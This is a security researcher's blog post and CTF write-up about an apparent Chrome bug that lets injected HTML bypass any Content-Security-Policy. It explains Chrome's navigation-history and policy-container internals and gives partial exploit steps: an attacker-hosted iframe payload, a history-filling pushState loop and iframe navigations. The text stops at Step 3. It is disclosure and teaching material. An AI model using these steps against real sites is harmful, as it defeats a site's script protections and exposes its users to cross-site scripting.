---
layout: post
title: "Bypass any CSP with iframes"
author: Macabely
date: 2027-01-01
tags: [csp-bypass, iframes, client-side, xss]
image: /research/articles/ArticleNo0024/1.jpg
profile_picture: /assets/images/macabely.jpg
handle: macabely
social_links: [https://x.com/Macabely97021]
description: "A Chrome 0-day that allows bypassing ANY Content-Security-Policy. We dive deep into policy containers, iframes, and history. Learn about the internals and deepest browser knowledge there is!"
permalink: /research/csp-bypass-0day
---

First of all, I want to thank [icesfont](https://x.com/icesfont2) for being with me on this whole journey, and [terjanq](https://x.com/terjanq) for speeding the report process.

I decided to publish this paper even tho people may not care anymore about reading writeups, or they care more about feeding it to their harness without actually understanding anything :). This research uses some features/internals of the browser that you might not be used to, so take your time and immerse yourself in the solution. The official Chrome source code will be referenced throughout with some explanations, not detailed tho, just enough to get the point across.


Long time ago, there was a [github issue](https://github.com/whatwg/html/issues/6809) being made that resulted in Chrome creating a [CL](https://chromium-review.googlesource.com/c/chromium/src/+/3735285) that was basically about getting the policy from the parent instead of history when dealing with srcdoc documents, and they made a decision to [**drop**](https://issues.chromium.org/issues/40226682#comment5) it. If that fix landed during that time, THIS BUG WOULD NEVER HAVE EXISTED WITH THAT IMPACT.

![](/research/articles/ArticleNo0024/lucky_us.png)

Their AI flagged that [issue](https://issues.chromium.org/issues/531182364) again with unrealistic limited POC, which is part of this chain and it got fixed this time in version 156. [CL](https://chromium-review.googlesource.com/c/chromium/src/+/8377282) got created 4 days before i submit my report, but i found a way more higher impact so they accepted it :)


What i found is a universal CSP bypass that only needs HTMLI and iframable page, according to their severity guidelines this should be S1, but they treated it as S2 an paid minimum bounty cause of it. I made an appeal and they refused it :(


I made a [CTF challenge](https://lab.ctbb.show/research/challenge-not-just-another-xss) about it so it can be explained easily. Congrats to the solvers there 🎉 Any other solves were AI hallucinations.

**Table of Contents**:

* TOC
{:toc}

## My Challenge

This challenge was first hosted at [PwnSec CTF 2026](https://ctftime.org/event/3159) (["Ibrahim's tea"](https://github.com/Macabely/my-ctf-challenges/tree/main/PwnSecCTF-2026/Ibrahim's%20tea/Ibrahim's%20tea)) and got 8 solves; they were all unintended because I added `--js-flags="--jitless"` instead of `--js-flags=--jitless` in the bot flags and the Chrome version had a couple of V8 CVEs that give you read/write in the bot container. I got annoyed; later on, one person "Zonkor" opened some tickets for hints. I gave him all the hints in the world (because I didn't really care :) ) and he managed to solve it about 2 hours after the CTF finished.

The challenge source code looks very simple:

```js
const http = require("http");

http.createServer((req, res) => {
  const url = new URL(req.url, "http://web:1337");
  const content = url.searchParams.get("content") ?? "";
  const rendered = content || "<span class=empty>No content provided.</span>";

  res.statusCode = 200;
  res.setHeader("Content-Security-Policy", "script-src 'none'");
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  res.setHeader("Connection", "close");
  res.end(`<!doctype html>
<section>
  <h2>Rendered content</h2>
  <div class="box">${rendered}</div>
</section>`);
}).listen(1337, "0.0.0.0");
```

User input in the `?content=` parameter is rendered as HTML, with a `Content-Security-Policy: script-src 'none'` header. There are no tricks specific to the Node `http` server, pure browser pwnage. You must execute arbitrary JavaScript in the origin of the challenge (XSS).

This seems like it should be a clearly impossible challenge, but we'll walk through in this post how we can **completely bypass the CSP**!!

## Chrome Internals
 
This research started with a simple question. When you request a page `/test` that has a CSP, then request another page `/best`, then navigate back again to `/test`, how does the browser know what's the right CSP?

This isn't immediately easy to answer for all scenarios, especially when dealing with frames and inheritance. The answer mostly lives in...... [Navigations](https://chromium.googlesource.com/chromium/src/+/master/docs/navigation.md) that i recommend reading first. A handful of Chrome data structures that we'll lean on throughout:

* `NavigationControllerImpl`: owns the tab's **list** of `NavigationEntryImpl` objects.
* `NavigationEntryImpl`: represents one joint session **history stop** for the complete frame tree; every history entry carries a unique ID `nav_entry_id` the controller uses to find the entry and navigate to it
* `FrameNavigationEntry` (FNE): stored inside a `NavigationEntryImpl`, holds the history **metadata** for one frame.
* `RenderFrameHost` (rfh): what is actually **loaded** and alive in a frame.
* [Policy Container](https://github.com/antosart/policy-container-explained): where the **policies** that apply to a document (its CSP and more) live.
* [`ComputeFinalPolicies`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=282-305): decides, by priority, which container is used.

Session history, BFCache, and the HTTP cache are separate mechanisms in browsers. A cross document history traversal may restore a live document from BFCache or perform a load through a network request, which may itself use the HTTP cache. For getting the policies, when dealing with http(s) URLs, Chrome constructs the policy container from the delivered response. For local URLs such as `about:srcdoc`, there is no network response, so Chrome must restore from stored history policies or from inherited policies.

```c++
  // Policies are either inherited from another document for local scheme, or
  // directly set from the delivered response.
  const GURL& url = navigation_handle->GetURL();
  if (!url.SchemeIsLocal()) {
    policies = delivered_policies_.Clone();
  } else if (history_policies_) {
    // For a local scheme, history policies should not incorporate delivered
    // ones as this may lead to duplication of some policies already stored in
    // history. For example, consider the following HTML:
    //    <iframe src="about:blank" csp="something">
    // This will store CSP: something in history. The next time we have a
    // history navigation we will have CSP: something twice.
    policies = history_policies_->Clone();
  } else {
    policies = ComputeInheritedPolicies(url, initiator_policies);
```

Chrome can't request `GET about:srcdoc`; there is no server to request. For those, `ComputeFinalPolicies` falls back to its second (history) or third (inheritance) priority as seen in the `else` cases above.

Let's give a simple example to understand the flow here:

![](/research/articles/ArticleNo0024/don_unerstan.png)

```html
<meta http-equiv="Content-Security-Policy" content="script-src 'nonce-NONCE'">
<iframe id=f srcdoc="<script nonce=NONCE>document.write(Math.random())</script><script>document.write('<b>bypass</b>')</script>"></iframe>
<button id=b>navigate the iframe away</button>
<script nonce=NONCE>
  b.onclick = () => f.contentWindow.location = '/away';
</script>
```

We have a page `/test` that has that srcdoc iframe. The iframe has two scripts; one has a nonce, and one doesn't. When you open this page in a fresh tab, Chrome will create a `NavigationControllerImpl` instance on that tab, which has all the session entries that can exist in the tab (including iframes). Alongside that, Chrome will create `NavigationEntryImpl` and `FrameNavigationEntry` instances. So once `/test` page is loaded, we will have this shape

```hql
NavigationControllerImpl
  NavigationEntryImpl #0
    FrameNavigationEntry(main) `/test`
    FrameNavigationEntry(iframe) `about:srcdoc`
```

If you navigate any of the iframes while the other stands still, Chrome will [share](https://github.com/whatwg/html/issues/8273#issuecomment-1242564543) the `FrameNavigationEntries` history items with `NavigationEntryImpl` history items, so if we navigate the iframe to `/away`, this is the new shape:

```hql
NavigationControllerImpl
  NavigationEntryImpl #0
    FrameNavigationEntry(main) `/test`
    FrameNavigationEntry(iframe) `about:srcdoc`
  NavigationEntryImpl #1
    FrameNavigationEntry(main) `/test`
    FrameNavigationEntry(iframe) `/away`
```

Entry `#1` isn't built from scratch, but because `FrameNavigationEntry` history items are *shared*, entry `#1` is basically entry `#0` [cloned](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=2895-2898) with one slot replaced:

```c++
std::unique_ptr<NavigationEntryImpl> new_entry =
    GetLastCommittedEntry()->CloneAndReplace(
        std::move(frame_entry), is_same_document, rfh->frame_tree_node(),
        frame_tree_->root());
```

If you pressed the back button, which will navigate back to the first entry, you will see a new random number: 

![](/research/articles/ArticleNo0024/outs.gif)

which indicates the old `about:srcdoc` document got rebuilt. What happened here? 

### History & navigations

When you hit the back button, the controller starts its checks. First, you need to know that each `FrameNavigationEntry` contains an item sequence number (ISN) that identifies a history item, and a document sequence number (DSN) that identifies a document ([docs](https://chromium.googlesource.com/chromium/src/+/main/docs/session_history.md#Identifying-Same_and-Cross_Document-Navigations)). Also, once you load a new page, Chrome creates a new `NavigationEntryImpl` object with a unique id `nav_entry_id` related to the new entry that just got created.

Let's trace the code step by step:

![](/research/articles/ArticleNo0024/2.png)

1. On `history.back()`, Chrome first picks the target by index in a [`pending_entry_`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=1640-1652) variable.

   ```c++
     DiscardNonCommittedEntries();
   
     DCHECK_EQ(nullptr, pending_entry_);
     DCHECK_EQ(-1, pending_entry_index_);
   
     pending_entry_ = entries_[index].get();
     pending_entry_index_ = index;
     pending_entry_->SetTransitionType(ui::PageTransitionFromInt(
         pending_entry_->GetTransitionType() | ui::PAGE_TRANSITION_FORWARD_BACK));
     return NavigateToExistingPendingEntry(
         ReloadType::NONE, initiator_rfh, soft_navigation_heuristics_task_id,
         navigation_api_key, actual_navigation_start);
   }
   ```

   It knows the target by checking the current index that we are on in the `entries_` list (we have 2 entries, so assume we have `entries_ = [ E0(id=15), E1(id=55) ]`; we are at `E1` right now), then decreases it by 1 since we only did one `history.back()`, so `pending_entry_` will be `E0` and `pending_entry_index_` will be `0`.
2. After that, Chrome copies the `nav_entry_id` variable of the entry we want to go to, which is `15` in our list.
3. Chrome then asks for all the frames that exist in that tab, one at a time: "Does this frame need to move, and if so, how?"
   
   There are three potential answers to this question:

   - don't touch it 
   - move it without destroying it 
   - destroy and rebuild it.

   Here the DSN/ISN comes into play. Chrome [creates](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4116-4141) a `new_item` variable, which is the target entry's FNE (FrameNavigationEntry) you want to go to, and an `old_item` variable, which is the current FNE that we are on right now. Then Chrome [compares](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4172-4199) between them.


   If the ISN from the `new_item` and `old_item` match, the frame won't move, which will be under the "don’t touch it" point.  
If ISN is different but the DSN is the same, that will be a **same-document navigation**. The frame will move, but with the same document, which will be under the "move it without destroying it" point.  
If the ISN and DSN are different, that will be a **cross-document navigation**. The frame will move, but its current document will be destroyed and a new one will be rebuilt, which will be under "destroy and rebuild it" point.

   
4. A navigation request [is made](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4217-4249) by `CreateNavigationRequestFromEntry(frame, pending_entry_, new_item, ...)`. 
   `pending_entry_` which is the target entry (`E0`) which is the `NavigationEntryImpl` entry, `new_item` which is the `FrameNavigationEntry` entry that belongs to that destination frame, Chrome uses them to copy the request’s common parameters like destination URL, sequence numbers, origin and initiator.... alongside everything needed to produce the new document. Once `CreateNavigationRequestFromEntry` method copies these values, it doesn't need any information from this entry anymore for now.  
   After `CreateNavigationRequestFromEntry` builds the request, [`FindFramesToNavigate`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4201-4211) collects it. [`NavigateToExistingPendingEntry`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=3697) calls [`navigator().Navigate`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4034-4057) to send the request. The controller then calls [`RendererDidNavigate`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=1838) method which calls [`ClassifyNavigation`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=1968-1971) to distinguish the navigation type between these [navigation types](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=2036-2073):

   ```c++
     switch (navigation_type) {
       case NAVIGATION_TYPE_MAIN_FRAME_NEW_ENTRY:
         RendererDidNavigateToNewEntry(...);      break;
       case NAVIGATION_TYPE_MAIN_FRAME_EXISTING_ENTRY:
         RendererDidNavigateToExistingEntry(...); break;
       case NAVIGATION_TYPE_NEW_SUBFRAME:
         RendererDidNavigateNewSubframe(...);     break;
       case NAVIGATION_TYPE_AUTO_SUBFRAME:
         RendererDidNavigateAutoSubframe(...);    break;
     ...
     }
   ```

   Each of those types has its own methods/functions. We are navigating an iframe back, not the main frame one, so [`AUTO_SUBFRAME`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_type.h;l=65-74) type will be chosen, which will get us into the `RendererDidNavigateAutoSubframe` method (discussed at next step). The different navigation types & behavior are explained in [`navigation_type.h`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_type.h).

   If the navigation is same-document navigation, Chrome doesn't choose a container for this navigated document. The same existing document keeps running, untouched, as said at point 3. If it's cross-document navigation, a new document gets rebuilt and Chrome must choose a policy for it based on these conditions [`ComputeFinalPolicies`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=282-305).

5. After the navigation commits, then in the `RendererDidNavigateAutoSubframe` method, the controller uses `nav_entry_id` to update the `last_committed_entry_index_` variable, so Chrome can know which entry we are on right now, [that only happens](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=2937-2971) if `nav_entry_id` is valid:

   ```c++
     if (const int nav_entry_id = request->commit_params().nav_entry_id) {
     // our example 'nav_entry_id' is 15, so the index is 0. entry_index is 0
       int entry_index = GetEntryIndexWithUniqueID(nav_entry_id);
       if (entry_index != -1 && entry_index != last_committed_entry_index_) {
   
         const GURL& dest_top_url = GetEntryAtIndex(entry_index)->GetURL();
         const GURL& current_top_url = GetLastCommittedEntry()->GetURL();
         if (current_top_url.SchemeIsHTTPOrHTTPS() &&
             dest_top_url.SchemeIsHTTPOrHTTPS() &&
             current_top_url.DeprecatedGetOriginAsURL() !=
                 dest_top_url.DeprecatedGetOriginAsURL()) {
           bad_message::ReceivedBadMessage(rfh->GetMainFrame()->GetProcess(),
                                           bad_message::NC_AUTO_SUBFRAME);
         }
         last_committed_entry_index_ = entry_index;  // 'last_committed_entry_index_' will be 0
         DiscardNonCommittedEntriesInternal(deferred_notifier);
   
         send_commit_notification = true;
       }
     }
   ```

6. Lastly, Chrome [records](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=2998-3016) the commit using `GetLastCommittedEntry()` method, which [returns](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=1164-1167) `entries_[last_committed_entry_index_]`:

   ```c++
   NavigationEntryImpl* last_committed = GetLastCommittedEntry();
   ...
   UpdateNavigationEntryDetails(last_committed, rfh, params, request,
                                update_policy, /*is_new_entry=*/false,
                                commit_details);
   ```

   [`UpdateNavigationEntryDetails`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=2339-2354) calls `AddOrUpdateFrameEntry()` method to update the `FrameNavigationEntry` (FNE entry) like explained here:
   
   ```c++
  // Update the FrameNavigationEntry.
  std::vector<GURL> redirects;
  entry->AddOrUpdateFrameEntry(
      rfh->frame_tree_node(), update_policy, params.item_sequence_number,
      params.document_sequence_number, params.navigation_api_key,
      rfh->GetSiteInstance(), nullptr, params.url,      // all the params are computed from the current renderer's commit
      GetCommittedOriginForFrameEntry(params, request),
      Referrer(*params.referrer),
      request ? request->common_params().initiator_origin : params.origin,
      request ? request->common_params().initiator_base_url : std::nullopt,
      request ? request->GetRedirectChain() : redirects, params.page_state,
      params.method, params.post_id, nullptr /* blob_url_loader_factory */,
      ComputePolicyContainerPoliciesForFrameEntry(          // meanwhile, the policy container is computed from the entry index lookup using `GetLastCommittedEntry()` without touching the current renderer document.
          rfh, request && request->IsSameDocument(),
          request ? request->DidEncounterError() : false,
          request ? request->common_params().url : params.url));
   ```

   When `AddOrUpdateFrameEntry` updates `FrameNavigationEntry`, it uses [`unique_name`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:third_party/blink/common/unique_name/unique_name_helper.cc;l=145-156) to find that iframe's FNE. For example: 
   
   If you have `<iframe name="b">` and `b` is unique across the whole frame. the `unique_name` will be `b`. Otherwise, Chrome falls back to a positional name built from ancestor names and sibling index. This is similar to "[iframe reparenting](https://blog.huli.tw/2024/09/07/en/idek-ctf-2024-iframe/#2-iframe-reparenting-and-bfcache)".

   Once [`AddOrUpdateFrameEntry`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_entry_impl.cc;l=1241-1281) finds the FNE, it decides if it will recreate or only update it like explained below:
   
   ```c++
   for (const auto& child : parent_node->children) {
     if (child->frame_entry->frame_unique_name() == unique_name) { // does the FNE exist?
       if (update_policy == UpdatePolicy::kReplace) {
         RemoveTreeNodeFromParent(child.get());
         break; // If yes but the policy (this is not the policy container) is `kReplace`, drop node => exits loop => create new FNE
         // kReplace is for cross document, look at /navigation_controller_impl.cc;l=2998-3009
       }
       if (child->frame_entry->document_sequence_number() != document_sequence_number) {
         child->children.clear();
       }
       child->frame_entry->UpdateEntry(...);      // update it
       return;
     }
   }
   // No entry exists yet, so create a new one.
   ```

   When Chrome records the entry, the policy container stored with it depends on the navigation if its same document or cross document. If the navigation is same-document nav, Chrome calls `ComputePolicyContainerPoliciesForFrameEntry()` method to copy the policy container from the [same document path](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=5394-5428) using `GetLastCommittedEntry()` method that resolves to `entries_[last_committed_entry_index_]`. Which might be an issue, cause `GetLastCommittedEntry()` might resolve to an entry that diverges from the current document being displayed, and it doesn't check the document. Chrome explained that in the comments when creating the [`old_item`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4116-4141) variable (also more clear at [`FrameNavigationEntry`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/frame_navigation_entry.h;l=29-39;bpv=0) class):
   ```c++
  // Use the RenderFrameHost's last committed FrameNavigationEntry to identify
  // which history item it is currently on, since this may be different than the
  // FrameNavigationEntry for the frame in the last committed NavigationEntry
  // (e.g., if a history navigation is targeting multiple frames and only some
  // have committed so far).
   ```
   It uses the frame's rfh using `last_committed_frame_entry()` method there, instead of `GetLastCommittedEntry()`. Which is safer.

  > When recording navigations, `AddOrUpdateFrameEntry()` method takes params from the renderer's commit (the current displayed document) to update the `FrameNavigationEntry` (FNE) entry. On the other hand, it doesn't take the policy container from the current displayed document. If navigation is same-document, `ComputePolicyContainerPoliciesForFrameEntry()` method takes the policy by searching the whole tab entry itself (`NavigationEntryImpl` entry) using `GetLastCommittedEntry()` method, not from the direct frame's FNE entry like `last_committed_frame_entry()` does. It first gets the `NavigationEntryImpl` entry from the `last_committed_entry_index_` variable, then it looks for the FNE entry inside it using the `unique_name` of the iframe. If it finds it, it reads it's policy and brings it back to `AddOrUpdateFrameEntry()`. The policy is read from the entry and written straight back to it, while the url, origin and sequence numbers are read from the live document. Nothing checks if that FNE from `GetLastCommittedEntry()` describes that live document or not. This might lead to getting the policy from an entry that is not related to the committed document.

   If it's a cross-document navigation, `ComputePolicyContainerPoliciesForFrameEntry()` copies the container from the [current live document](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=5427-5428) using the frame’s rfh.
   
In our example, the main page is the same because we only navigate the iframe. Chrome first loads `/test` which also loads the iframe `about:srcdoc` document and makes the shape mentioned earlier. It needs to choose the policy container for that iframe so it reaches the else branch at `ComputeFinalPolicies` method:

```c++
  if (!url.SchemeIsLocal()) {
    policies = delivered_policies_.Clone();
  } else if (history_policies_) {
    policies = history_policies_->Clone();
  } else {
    policies = ComputeInheritedPolicies(url, initiator_policies);
    IncorporateDeliveredPoliciesForLocalURL(policies);
  }
```

Since this is a local scheme and fresh navigation, the policy comes from the parent with its CSP `script-src 'nonce-NONCE'`. In recording, Chrome will copy the container from that live document and record it in the history entry list.

We navigated the `f` iframe from `about:srcdoc` to `/away` then navigate back. Those are different documents, so they will have different DSN/ISN; that's a **cross-document** navigation. In this type of navigation, the iframe will be destroyed and reconstructed with a new document. The policy will come from the `else if` branch this time since the frame has history entries now, and that policy will be recorded from the live document (`about:srcdoc` document) and updated into that entry. That's why you see a new number from `Math.random()` indicating the document got rebuilt, while the other "bypass" script didn't trigger because the iframe still has the right policy container.

---

That's what happens behind the scenes. If you were really attentive, you might have noticed steps 5 and 6 have a weird edge case. In step 5, it first checks if `entry_index` exists and matches an existing entry by using `nav_entry_id` variable. After that, it updates `last_committed_entry_index_` variable to that entry. This triggers in step 6, where `GetLastCommittedEntry` method gets called, which also uses that `last_committed_entry_index_` to return `entries_[last_committed_entry_index_]` (the entry at that index), and `UpdateNavigationEntryDetails` calls `AddOrUpdateFrameEntry` for recording the navigation which calls `ComputePolicyContainerPoliciesForFrameEntry` method that has a same document path that gets the policy based on that entry too.

**But what if `nav_entry_id` doesn't exist?**   
What if in a middle of traversal, Chrome can't find that `nav_entry_id` to find the index of the entry in the `entries_` list?  
In that case, step 5 wouldn't update `last_committed_entry_index_` to the current entry, it would be **skipped**. However, the navigation request from `CreateNavigationRequestFromEntry` in step 4 would be created just fine; Chrome will make the request, display the new document and step 6 then runs anyway. `UpdateNavigationEntryDetails` method will record that navigation that just committed. It will call `AddOrUpdateFrameEntry` which will get the metadata from the current displayed document that navigation made and `ComputePolicyContainerPoliciesForFrameEntry` method will be called to get the policy, it's same document path uses `GetLastCommittedEntry` method that return `entries_[last_committed_entry_index_]` to get the policy. **But....** `last_committed_entry_index_` didn't move in step 5, it holds a different entry than the one the navigation made in step 4. In recording, Chrome will use this old `last_committed_entry_index_` value (since it wasn't updated) to get the policy. This means the new document will be recorded into a wrong entry, and the policy container will be read from that wrong entry too. 

We need a way to make `nav_entry_id` not valid so that `last_committed_entry_index_` doesn't move, and a same-document navigation so when recording, `ComputePolicyContainerPoliciesForFrameEntry()` method takes the policy from a wrong entry (the entry that didn't move while it should) that is not related to the displayed document.

This is the key that will allow us to render a document with another (no) CSP.

## The Exploit

![](/research/articles/ArticleNo0024/maze.png)

There are different ways to approach this. We're going to use 4 iframes here, 3 in our attacker page and 1 injected in the victim page:

1. `ctl` (control) iframe that points to `/ctl` on the attacker origin. This is the HTML payload we inject in the target:

   ```html
   <iframe name="ctl" src="https://attacker/ctl"></iframe>
   ```

2. The `/ctl` page itself will have 2 iframes, `a` and `c`. The `c` iframe will be on the attacker origin with path `/c?v=0` while the `a` iframe will be on the victim origin `web:1337`:

   ```js
   const escapeHtml = value => value
  .replace(/&/g, "&amp;")
  .replace(/"/g, "&quot;")
  .replace(/</g, "&lt;")
  .replace(/>/g, "&gt;");

   const payload = `<script>alert(origin)<\/script>`;
   const routes = {
   
   "/ctl": (res) => {
       send(res, `
   <iframe name="a" src="http://web:1337/?content=<iframe name='b' srcdoc='${escapeHtml(payload)}'></iframe>"></iframe>
   <iframe name="c" src="/c?v=0"></iframe>
   `
   ```

3. Iframe `a` has an srcdoc iframe (`b`) that contains the payload, and because it has `srcdoc` it currently inherits the parent iframe `a`'s origin and CSP. Iframe `b` starts at `about:srcdoc`.

So at first we have:

```hql
NavigationEntryImpl
  FNE(ctl) `/ctl`
    FNE(a) `web:1337`
      FNE(b) `about:srcdoc`
    FNE(c) `/c?v=0`
```

With the following initiators:

* `ctl` hosted on `/ctl`. top-level `web:1337` document created it, so the initiator is `web:1337`
* `a` hosted on `web:1337`. Attacker `ctl` created it, so the attacker is the initiator
* `c` hosted on `/c?v=0`. Attacker `ctl` created it, so the attacker is the initiator
* `b` was created by its parent `a`; therefore, the initiator is `web:1337`

One extra caveat is that when you open a new tab, an empty [`about:blank`](https://chromium.googlesource.com/chromium/src/+/lkgr/docs/special_case_urls.md#about_blank) document gets created first. For example, if you open Chrome now, the new tab will be opened at `about:blank` and Chrome will navigate it to `chrome://new-tab-page`. This navigation will have an entry in the `entries_` list:

![Browser console showing history length 1 on new tab](/research/articles/ArticleNo0024/image.png)

Here the challenge bot does the same thing, since it first opens a new page in the context `page = await browser.newPage()` then uses that page to `goto()` to any new URL (related to [Ibrahim's tea](https://github.com/Macabely/my-ctf-challenges/tree/main/PwnSecCTF-2026/Ibrahim's%20tea)).

### Step 1: First load

```html
<!-- ctl iframe -->
<iframe name="a" src="http://web:1337/?content=<iframe name='b' srcdoc='${escapeHtml(payload)}'></iframe>"></iframe>
<iframe name="c" src="/c?v=0"></iframe>
```

The victim page will have that `ctl` iframe, which will load those other frames too. This is a fresh navigation; we are not restoring anything yet. Going step by step, first the top-level victim page is loaded:

1. Chrome creates `NavigationEntryImpl` entry with one root `FrameNavigationEntry` for the main page, and a unique `nav_entry_id`. The other 4 subframe slots don't exist yet; they are added later.
   
   The navigation type will be chosen: The main frame `web:1337/` will be `MAIN_FRAME_NEW_ENTRY` while the other iframes will take the `AUTO_SUBFRAME` path.
   Writing `last_committed_entry_index_` will take different path since this is main frame navigation and Chrome chooses [`NAVIGATION_TYPE_MAIN_FRAME_NEW_ENTRY`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=2041-2047) for the navigation type which has its own methods/functions like we said before, it will call [`InsertOrReplaceEntry`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=3662-3664) at the end. This appends a new entry to `entries_` list, which already holds one slot for the `about:blank` document, so `static_cast<int>(entries_.size()) - 1` evaluates to `1` and `last_committed_entry_index_` becomes `1`, which is correct. `entries_` list now has `entries_ = [about:blank, web:1337]`. 
   
   Meanwhile, the iframes `ctl`, `a`, `b`, `c` will take the `AUTO_SUBFRAME` path. Also, we are only navigating the bot to `web:1337` not the iframes. The iframes just come with `web:1337`, the browser didn't initiate anything about those iframes, but the renderer did, and it will make the iframe's `nav_entry_id` 0 (note this, we will need it at [extra](#extra-bypassing-frame-src) part). The `last_committed_entry_index_` won't be updated for those iframes because its `nav_entry_id` is 0. It will hold the same value the main frame already added, which is `1`.

2. The `web:1337/` page is an http URL, so `ComputeFinalPolicies` takes the [first branch](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=293-294). This is the *delivered response* path mentioned at the start. For a non local scheme, the container is set directly from the response delivered by the server or the cache.

   ```c++
     // Policies are either inherited from another document for local scheme, or
     // directly set from the delivered response.
     const GURL& url = navigation_handle->GetURL();
     if (!url.SchemeIsLocal()) {
       policies = delivered_policies_.Clone();
    }  else if (history_policies_) {
    policies = history_policies_->Clone();
  } else {
    policies = ComputeInheritedPolicies(url, initiator_policies);
...
   ```

   The same happens for all the iframes except `b` since it uses `srcdoc` (local) and this is a fresh navigation (no history), `ComputeFinalPolicies` will take the [third branch](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=303-305).

3. `UpdateNavigationEntryDetails` will call `AddOrUpdateFrameEntry`; its [subframe branch](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_entry_impl.cc;l=1269-1281) will start looping on the frames `unique_name` to see if it already exists or not. It does not exist yet, so it will create a new `FrameNavigationEntry` (FNE) per frame.

   You can imagine Chrome having this shape for the current entry:
   
   ```hql
   NavigationEntryImpl #0 history.length === 1
     FNE(root) `about:blank`
     
   NavigationEntryImpl #1 history.length === 2
     FNE(root) `web:1337/?content=…`
       FNE(ctl) `/ctl`
         FNE(a) `web:1337/?content=…`
           FNE(b) `about:srcdoc`
         FNE(c) `/c?v=0`
   ```

### Step 2: Fill session history

```html
<!-- ctl iframe -->
<script>
...
 for (let i = 1; history.length < 47; i++) {
    history.pushState(null, "", "#p" + i);
  }
...
</script>
```

In the steps explained above, we need a way to make `nav_entry_id` no longer resolve to an entry in `entries_` list when we navigate back, to make `last_committed_entry_index_` hold an old entry while the document being rendered is totally different. A way to do this is to overflow the session history a tab can hold, which is [50](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:third_party/blink/public/common/history/session_history_constants.h;l=11) (there are other/easier ways to achieve the same result).  
We're going to navigate the `ctl` iframe 45 more times with `pushState` while others stand still. This will make the other frames FNE be [shared](https://github.com/whatwg/html/issues/8273#issuecomment-1242564543) across those entries that `pushState` is going to make.

After this we're going to have:

```hql
NavigationEntryImpl #46 history.length === 47
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl#p45`
      FNE(a) `web:1337/?content=…`
        FNE(b) `about:srcdoc`
      FNE(c) `/c?v=0`
```

### Step 3: Plant the empty CSP

```js
// ctl iframe
window.open("about:srcdoc#x", "b");
window.open("/c?v=1", "c");
window.open("/hold", "b")
```

1. Iframe `b` is on `about:srcdoc`; now we do a hash navigation to `about:srcdoc#x` which is [same-document](https://chromium.googlesource.com/chromium/src/+/refs/tags/140.0.7339.27/docs/navigation_concepts.md#same_document-and-cross_document-navigations) navigation like the `pushState` we did in step 2.
2. Navigating iframe `c` *away* to any route, `/c?v=1` for example, a cross-document navigation.
3. Then we navigate `b` again to `/hold` which will first respond immediately, but will stall the next time it is requested.

Now we have this shape:

```hql
NavigationEntryImpl #49 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl#p45`
      FNE(a) `web:1337/?content=…`
        FNE(b) `/hold`
      FNE(c) `/c?v=1`
```

